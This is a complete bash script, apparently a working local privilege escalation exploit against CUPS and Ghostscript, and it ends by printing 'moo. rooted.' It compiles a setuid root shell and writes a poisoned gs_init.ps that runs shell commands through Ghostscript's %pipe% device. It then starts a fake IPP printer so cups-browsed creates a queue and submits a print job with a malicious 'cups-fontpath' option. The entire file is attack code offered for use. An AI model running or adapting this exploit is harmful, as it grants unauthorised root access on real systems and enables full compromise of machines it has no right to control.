#!/usr/bin/env bash
set -euo pipefail

cat <<'EOF'
\|/          (__)
     `\------(oo)
       ||    (__)
       ||w--||     \|/
EOF

rootsh="$(pwd)/mooshell"
proof="$(pwd)/.mooshell-proof"
dir=$(mktemp -d /tmp/cups-lpe.XXXXXX)
queue="graze_$$_$(date +%s)"
port=$((18000 + RANDOM % 20000))
jobnum=""

cancel_and_drain() {
    if [[ -n "$jobnum" ]]; then
        timeout 5 cancel "$jobnum" 2>/dev/null || true
    fi
    timeout 5 cancel -a "$queue" 2>/dev/null || true
    local tries=0
    while pgrep -f "implicitclass://$queue/" >/dev/null 2>&1 && (( tries < 20 )); do
        sleep 0.5
        (( tries++ ))
    done
}

cleanup() {
    local ec=$?
    set +e
    cancel_and_drain
    if [[ -n "${pid:-}" ]]; then
        kill "$pid" 2>/dev/null
        wait "$pid" 2>/dev/null
    fi
    rm -rf "$dir"
    exit "$ec"
}
trap cleanup EXIT INT TERM

pkill -f "ippeveprinter.*graze_" 2>/dev/null || true
sleep 0.5

if ! timeout 5 lpstat -r >/dev/null 2>&1; then
    echo "[-] cupsd not responding — stuck implicitclass backends from a previous run"
    echo "    fix: sudo kill -9 \$(pgrep -f implicitclass://graze_)"
    echo "    then: sudo systemctl restart cups"
    exit 1
fi

timeout 5 cancel -a 2>/dev/null || true

cat > "$dir/rootsh.c" <<'CEOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(void) {
    if (setgid(0) != 0) {
        perror("setgid");
        return EXIT_FAILURE;
    }
    if (setuid(0) != 0) {
        perror("setuid");
        return EXIT_FAILURE;
    }
    execl("/bin/bash", "bash", (char *)NULL);
    perror("execl");
    return EXIT_FAILURE;
}
CEOF
gcc -Wall -Wextra -Werror -pedantic -std=c11 -o "$rootsh" "$dir/rootsh.c" -O2
rm -f "$dir/rootsh.c"

mkdir -p "$dir/gs" "$dir/spool"

init=$(find /usr/share/ghostscript -name gs_init.ps -print -quit 2>/dev/null)
if [[ -z "$init" ]]; then
    echo "[-] gs_init.ps not found"
    exit 1
fi
rev=$(awk '!/^[[:space:]]*%/ && NF {print $1; exit}' "$init")

cat > "$dir/gs/gs_init.ps" <<EOF
$rev
dup revision ne { 1 .quit } if pop
(%pipe%sh -c 'chown root:root $rootsh && chmod 4755 $rootsh && id > $proof 2>&1') (r) file
closefile
0 .quit
EOF

ippeveprinter -p "$port" -d "$dir/spool" \
    -f image/pwg-raster -F image/pwg-raster "$queue" \
    >"$dir/ippeve.log" 2>&1 &
pid=$!

sleep 0.5
if ! kill -0 "$pid" 2>/dev/null; then
    echo "[-] ippeveprinter failed to start:"
    cat "$dir/ippeve.log" 2>/dev/null
    exit 1
fi
echo "[+] ippeveprinter running on port $port (pid $pid)"

echo "[*] waiting for cups-browsed to pick up the queue (up to 90s)..."
found=0
for i in $(seq 1 90); do
    if timeout 3 lpstat -v 2>/dev/null | grep -Fq "$queue"; then
        found=1
        echo "[+] queue discovered after ${i}s"
        break
    fi
    sleep 1
done

if (( found == 0 )); then
    echo "[-] queue never appeared"
    exit 1
fi

echo "[*] waiting for queue to become routable..."
routable=0
for i in $(seq 1 30); do
    if timeout 3 lpstat -p "$queue" 2>/dev/null | grep -qE 'idle|enabled'; then
        routable=1
        echo "[+] queue routable after additional ${i}s"
        break
    fi
    sleep 1
done

if (( routable == 0 )); then
    echo "[-] queue appeared but never became routable"
    timeout 3 lpstat -p "$queue" 2>/dev/null || true
    exit 1
fi

sleep 3

submit_and_wait() {
    local lp_out
    lp_out=$(timeout 10 lp -d "$queue" -o "cups-fontpath=$dir/gs" /etc/hostname 2>&1) || {
        echo "[-] lp failed: $lp_out"
        return 1
    }
    echo "[+] $lp_out"
    jobnum=$(echo "$lp_out" | grep -oP 'request id is \K[^ ]+' || true)

    for i in $(seq 1 30); do
        if [[ -u "$rootsh" ]]; then
            echo "[+] suid set after ${i}s"
            return 0
        fi
        sleep 1
    done
    return 1
}

echo "[*] submitting print job with poisoned fontpath..."
attempt=1
max_attempts=3
while (( attempt <= max_attempts )); do
    if submit_and_wait; then
        break
    fi

    if [[ -u "$rootsh" ]]; then
        break
    fi

    echo "[*] attempt $attempt failed, cancelling and retrying..."
    cancel_and_drain
    jobnum=""

    if (( attempt == max_attempts )); then
        break
    fi

    sleep 3
    (( attempt++ ))
done

echo "[*] cancelling held job to prevent retry zombies..."
cancel_and_drain

if [[ ! -u "$rootsh" ]]; then
    echo "[-] suid not set after $max_attempts attempts"
    tail -5 "$dir/ippeve.log" 2>/dev/null || true
    rm -f "$rootsh"
    exit 1
fi

echo ""
echo "moo. rooted."
cat "$proof" 2>/dev/null
rm -f "$proof"
echo ""
ls -la "$rootsh"
echo "./mooshell for root shell"
